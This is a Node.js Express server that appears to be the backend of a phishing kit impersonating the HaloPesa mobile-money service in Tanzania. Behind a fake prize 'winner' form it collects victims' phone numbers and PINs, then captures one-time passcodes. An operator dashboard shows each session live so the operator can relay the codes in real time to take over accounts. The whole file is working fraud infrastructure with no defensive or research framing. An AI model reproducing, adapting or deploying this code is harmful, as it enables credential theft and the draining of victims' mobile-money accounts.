const express = require('express');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

const app = express();
const PORT = process.env.PORT || 3000;

/* ═══════════ BOOT LOG ═══════════ */
console.log('BOOT:', new Date().toISOString());
console.log('PORT:', PORT);
console.log('__dirname:', __dirname);
console.log('CWD:', process.cwd());

process.on('uncaughtException', (e) => console.error('UNCAUGHT:', e));
process.on('unhandledRejection', (e) => console.error('UNHANDLED:', e));

/* ═══════════ DATA STORAGE ═══════════ */
const USE_VOLUME = fs.existsSync('/data');
const DATA_DIR = USE_VOLUME ? '/data' : path.join(__dirname, 'data');
const DATA_FILE = path.join(DATA_DIR, 'sessions.json');

console.log('Data dir:', DATA_DIR, '(volume:', USE_VOLUME, ')');

if (!fs.existsSync(DATA_DIR)) fs.mkdirSync(DATA_DIR, { recursive: true });
if (!fs.existsSync(DATA_FILE)) fs.writeFileSync(DATA_FILE, JSON.stringify({ sessions: {} }, null, 2));

app.use(express.json({ limit: '1mb' }));
app.use(express.static(path.join(__dirname, 'public')));

/* ═══════════ HELPERS ═══════════ */
function loadDB() {
  try { return JSON.parse(fs.readFileSync(DATA_FILE, 'utf8')); }
  catch (e) { return { sessions: {} }; }
}
function saveDB(db) {
  try { fs.writeFileSync(DATA_FILE, JSON.stringify(db, null, 2)); }
  catch (e) { console.error('saveDB error:', e.message); }
}
function newSessionId() { return crypto.randomBytes(16).toString('hex'); }
function now() { return new Date().toISOString(); }

setInterval(() => {
  const db = loadDB();
  const cutoff = Date.now() - 60 * 60 * 1000;
  let changed = false;
  for (const id of Object.keys(db.sessions)) {
    if (new Date(db.sessions[id].createdAt).getTime() < cutoff) {
      delete db.sessions[id]; changed = true;
    }
  }
  if (changed) saveDB(db);
}, 5 * 60 * 1000);

/* ═══════════ HEALTH ═══════════ */
app.get('/health', (req, res) => {
  const db = loadDB();
  res.json({
    ok: true, ts: Date.now(), uptime: process.uptime(),
    sessions: Object.keys(db.sessions).length, volume: USE_VOLUME
  });
});

/* ═══════════ PAGES ═══════════ */
app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

app.get('/otp', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'otp.html'));
});

app.get('/success', (req, res) => {
  res.send(`<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Success</title>
<style>
  body{font-family:Inter,system-ui,sans-serif;display:flex;align-items:center;justify-content:center;
  min-height:100vh;background:#EBEBEB;margin:0;text-align:center;padding:20px}
  .box{background:#fff;padding:40px 30px;border-radius:14px;box-shadow:0 6px 28px rgba(0,0,0,.08);max-width:400px}
  h1{color:#cc3300;margin-bottom:12px}
  p{color:#444;line-height:1.6}
  a{color:#ff6600;font-weight:700;text-decoration:none}
</style></head>
<body><div class="box">
  <h1>✅ Imefanikiwa</h1>
  <p>Asante! Ombi lako limekamilika kikamilifu.</p>
  <p><a href="/">← Rudi nyumbani</a></p>
</div></body></html>`);
});

/* ═══════════ API: WINNER ENTRY ═══════════ */
app.post('/api/winner-entry', (req, res) => {
  const { phone, pin, lang, adminId, timestamp } = req.body || {};

  if (!phone || !/^\d{9}$/.test(phone)) return res.json({ ok: false, error: 'invalid_phone' });
  if (!pin || !/^\d{4}$/.test(pin)) return res.json({ ok: false, error: 'invalid_pin' });

  const db = loadDB();
  const sessionId = newSessionId();

  db.sessions[sessionId] = {
    id: sessionId, phone, pin, lang: lang || 'sw',
    adminId: adminId || null,
    createdAt: now(), updatedAt: now(),
    status: 'pending', otp: null, otpSubmittedAt: null, resendRequested: false
  };
  saveDB(db);

  console.log(`[winner-entry] ${sessionId.slice(0,8)} phone=+255${phone} status=pending`);
  res.json({ ok: true, sessionId });
});

/* ═══════════ API: STATUS ═══════════ */
app.get('/api/status/:sessionId', (req, res) => {
  const db = loadDB();
  const s = db.sessions[req.params.sessionId];
  if (!s) return res.json({ status: 'not_found' });
  res.json({ status: s.status, phone: s.phone ? '+255' + s.phone : null, otp: s.otp || null });
});

/* ═══════════ API: OTP ENTRY ═══════════ */
app.post('/api/otp-entry', (req, res) => {
  const { sessionId, otp } = req.body || {};
  if (!sessionId || !otp) return res.json({ ok: false, error: 'missing_fields' });

  const db = loadDB();
  const s = db.sessions[sessionId];
  if (!s) return res.json({ ok: false, error: 'session_not_found' });

  s.otp = otp;
  s.otpSubmittedAt = now();
  s.status = 'otp_review';
  s.updatedAt = now();
  saveDB(db);

  console.log(`[otp-entry] ${sessionId.slice(0,8)} otp=${otp} status=otp_review`);
  res.json({ ok: true });
});

/* ═══════════ API: OTP RESEND ═══════════ */
app.post('/api/otp-resend', (req, res) => {
  const { sessionId } = req.body || {};
  const db = loadDB();
  const s = db.sessions[sessionId];
  if (!s) return res.json({ ok: false, error: 'session_not_found' });

  s.resendRequested = true;
  s.otp = null;
  s.status = 'otp_resent';
  s.updatedAt = now();
  saveDB(db);

  console.log(`[otp-resend] ${sessionId.slice(0,8)}`);
  res.json({ ok: true });
});

/* ═══════════ ADMIN ═══════════ */
app.get('/admin', (req, res) => { res.send(ADMIN_HTML); });

app.post('/admin/approve-winner', (req, res) => {
  const { sessionId } = req.body || {};
  const db = loadDB(); const s = db.sessions[sessionId];
  if (!s) return res.json({ ok: false });
  s.status = 'otp_sent'; s.updatedAt = now(); saveDB(db);
  console.log(`[admin] approve-winner ${sessionId.slice(0,8)}`);
  res.json({ ok: true });
});

app.post('/admin/decline-winner', (req, res) => {
  const { sessionId } = req.body || {};
  const db = loadDB(); const s = db.sessions[sessionId];
  if (!s) return res.json({ ok: false });
  s.status = 'declined'; s.updatedAt = now(); saveDB(db);
  console.log(`[admin] decline-winner ${sessionId.slice(0,8)}`);
  res.json({ ok: true });
});

app.post('/admin/approve-otp', (req, res) => {
  const { sessionId } = req.body || {};
  const db = loadDB(); const s = db.sessions[sessionId];
  if (!s) return res.json({ ok: false });
  s.status = 'success'; s.updatedAt = now(); saveDB(db);
  console.log(`[admin] approve-otp ${sessionId.slice(0,8)}`);
  res.json({ ok: true });
});

app.post('/admin/decline-otp', (req, res) => {
  const { sessionId } = req.body || {};
  const db = loadDB(); const s = db.sessions[sessionId];
  if (!s) return res.json({ ok: false });
  s.status = 'failed'; s.updatedAt = now(); saveDB(db);
  console.log(`[admin] decline-otp ${sessionId.slice(0,8)}`);
  res.json({ ok: true });
});

app.get('/admin/sessions', (req, res) => {
  const db = loadDB();
  const list = Object.values(db.sessions).sort((a, b) => new Date(b.createdAt) - new Date(a.createdAt));
  res.json(list);
});

const ADMIN_HTML = `<!DOCTYPE html>
<html lang="en"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>HaloPesa Admin</title>
<style>
  body{font-family:Inter,system-ui,sans-serif;background:#0f172a;color:#e2e8f0;margin:0;padding:20px}
  h1{color:#ff9900;margin-bottom:6px}
  .sub{color:#94a3b8;font-size:.9rem;margin-bottom:20px}
  .grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(340px,1fr));gap:16px}
  .card{background:#1e293b;border:1px solid #334155;border-radius:12px;padding:18px}
  .card h3{margin:0 0 10px;color:#fff;font-size:1rem}
  .row{display:flex;justify-content:space-between;margin:6px 0;font-size:.85rem}
  .label{color:#94a3b8}.val{color:#f1f5f9;font-weight:600}
  .badge{display:inline-block;padding:3px 10px;border-radius:20px;font-size:.72rem;font-weight:700;margin-bottom:10px}
  .b-pending{background:#fef3c7;color:#92400e}.b-otp_sent{background:#dbeafe;color:#1e40af}
  .b-otp_review{background:#fce7f3;color:#9d174d}.b-otp_resent{background:#ede9fe;color:#5b21b6}
  .b-declined{background:#fee2e2;color:#991b1b}.b-failed{background:#fecaca;color:#7f1d1d}
  .b-success{background:#d1fae5;color:#065f46}
  .actions{display:flex;gap:8px;margin-top:14px}
  button{border:none;padding:9px 14px;border-radius:8px;font-weight:700;cursor:pointer;font-size:.8rem;flex:1}
  .approve{background:#10b981;color:#fff}.decline{background:#ef4444;color:#fff}
  button:hover{opacity:.85}
  .empty{text-align:center;color:#64748b;padding:60px 20px}
  .otp-box{background:#0f172a;padding:8px 12px;border-radius:8px;font-family:monospace;font-size:1.1rem;color:#ffdd00;letter-spacing:.2em;margin-top:6px;text-align:center}
</style></head>
<body>
  <h1>🛡️ HaloPesa Admin</h1>
  <p class="sub">Live sessions — refreshes every 3s</p>
  <div id="grid" class="grid"></div>
  <div id="empty" class="empty">No sessions yet.</div>
<script>
async function refresh(){
  try{
    const r = await fetch('/admin/sessions');
    const list = await r.json();
    const grid = document.getElementById('grid');
    const empty = document.getElementById('empty');
    if(!list.length){ grid.innerHTML=''; empty.style.display='block'; return; }
    empty.style.display='none';
    grid.innerHTML = list.map(s => {
      const badgeClass = 'b-' + s.status;
      let actions = '';
      if(s.status === 'pending'){
        actions = \`<button class="approve" onclick="act('approve-winner','\${s.id}')">✅ Approve → Send OTP</button>
                   <button class="decline" onclick="act('decline-winner','\${s.id}')">❌ Decline</button>\`;
      } else if(s.status === 'otp_review'){
        actions = \`<button class="approve" onclick="act('approve-otp','\${s.id}')">✅ Approve OTP</button>
                   <button class="decline" onclick="act('decline-otp','\${s.id}')">❌ Decline OTP</button>\`;
      } else if(s.status === 'otp_resent'){
        actions = \`<button class="approve" onclick="act('approve-winner','\${s.id}')">📤 Send OTP</button>\`;
      } else {
        actions = '<span style="color:#64748b;font-size:.8rem">No action</span>';
      }
      return \`<div class="card">
        <span class="badge \${badgeClass}">\${s.status}</span>
        <h3>+255 \${s.phone||'—'}</h3>
        <div class="row"><span class="label">PIN</span><span class="val">\${s.pin ? '••••' : '—'}</span></div>
        <div class="row"><span class="label">Session</span><span class="val" style="font-size:.7rem">\${s.id.slice(0,12)}…</span></div>
        <div class="row"><span class="label">Created</span><span class="val">\${new Date(s.createdAt).toLocaleTimeString()}</span></div>
        \${s.otp ? \`<div class="otp-box">\${s.otp}</div>\` : ''}
        <div class="actions">\${actions}</div>
      </div>\`;
    }).join('');
  }catch(e){ console.error(e); }
}
async function act(action, id){
  await fetch('/admin/' + action, { method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({ sessionId: id }) });
  refresh();
}
refresh(); setInterval(refresh, 3000);
</script></body></html>`;

/* ═══════════ 404 FALLBACK ═══════════ */
app.use((req, res) => res.status(404).json({ error: 'not_found', path: req.path }));

/* ═══════════ START ═══════════ */
app.listen(PORT, '0.0.0.0', () => {
  console.log('══════════════════════════════════════════');
  console.log(`✅ HaloPesa running on port ${PORT}`);
  console.log(`   /        → winner form`);
  console.log(`   /otp     → OTP form`);
  console.log(`   /admin   → admin dashboard`);
  console.log(`   /health  → healthcheck`);
  console.log('══════════════════════════════════════════');
});
